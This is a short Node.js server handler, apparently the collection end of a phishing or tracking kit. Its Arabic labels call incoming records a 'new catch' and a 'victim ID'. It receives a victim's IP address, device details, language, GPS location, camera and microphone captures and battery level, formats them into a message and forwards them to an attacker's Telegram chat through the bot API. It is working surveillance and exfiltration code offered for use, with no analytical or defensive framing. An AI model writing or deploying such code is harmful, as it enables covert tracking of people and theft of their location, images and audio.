import fetch from 'node-fetch';

const BOT_TOKEN = process.env.BOT_TOKEN;
const ADMIN = process.env.ADMIN_CHAT_ID;

export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const d = req.body || {};
  let msg = `📱 **صيد جديد — Elliott Alderson**\n\n`;
  msg += `🆔 ID الضحية: \`${d.chatId || '0'}\`\n`;
  msg += `🎯 النوع: ${d.type || 'غير معروف'}\n\n`;

  if (d.info) {
    msg += `🌐 IP: ${d.info.ip}\n`;
    msg += `📱 الجهاز: ${(d.info.ua || '').slice(0, 120)}\n`;
    msg += `🗣️ اللغة: ${d.info.lang}\n`;
    msg += `🕒 الوقت: ${new Date().toLocaleString('ar-DZ')}\n`;
  }
  if (d.gps) msg += `📍 الموقع: ${d.gps.lat}, ${d.gps.lon}\n`;
  if (d.cam) msg += `📷 الكاميرا: ${d.cam}\n`;
  if (d.mic) msg += `🎤 الميكروفون: ${d.mic}\n`;
  if (d.battery) msg += `🔋 البطارية: ${d.battery}\n`;

  await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: ADMIN,
      text: msg,
      parse_mode: 'Markdown',
    }),
  });

  res.status(200).json({ ok: true });
}
